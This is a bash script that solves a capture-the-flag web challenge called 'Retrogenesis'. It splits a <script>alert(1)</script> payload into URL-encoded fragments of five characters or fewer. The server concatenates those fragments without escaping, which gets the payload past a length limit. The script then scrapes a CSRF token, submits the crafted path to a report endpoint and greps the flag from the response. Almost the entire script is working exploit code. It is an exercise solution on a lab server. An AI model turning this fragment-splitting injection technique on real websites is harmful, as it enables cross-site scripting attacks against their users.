#!/bin/bash
# SPDX-License-Identifier: BSD-3-Clause
PORT=30024

if [[ $1 == "local" ]]; then
  url='http://127.0.0.1:'$PORT
elif [[ $1 == "remote" ]] && [[ -z $2 ]]; then
  url='http://141.85.224.101:'$PORT
elif [[ $# -ne 2 ]]; then
  echo "Usage:"
  echo "$0 {local,remote}"
  echo "or"
  echo "$0 <ip> <port>"
  exit 1
else
  url='http://'$1':'$2
fi

# The values of the last level (field4xx, at most 5 characters each) are
# glued together in this order to build the first level, printed without
# escaping: field411 field433 field424 field414 field423 field422 field431
# field443. We split <script>alert(1)</script> into pieces that fit.
path='/?field411=%3Cscri&field433=pt%3Eal&field424=ert(1&field414=)%3C%2Fsc&field423=ript%3E'

echo "Start exploit for Retrogenesis"
cookies=$(mktemp)
trap 'rm -f "$cookies"' EXIT

# Get a CSRF token and a player cookie.
csrf=$(curl -s -c "$cookies" "$url/report/" \
  | grep -o 'name="csrfmiddlewaretoken" value="[^"]*"' \
  | cut -d '"' -f 4)

flag=$(curl -s -b "$cookies" -c "$cookies" "$url/report/" \
  -H "Referer: $url/report/" \
  --data-urlencode "csrfmiddlewaretoken=$csrf" \
  --data-urlencode "path=$path" \
  | grep -o "SSS{[^}]*}")

echo "Flag is $flag"
echo "----------------------------"
[[ -n $flag ]]
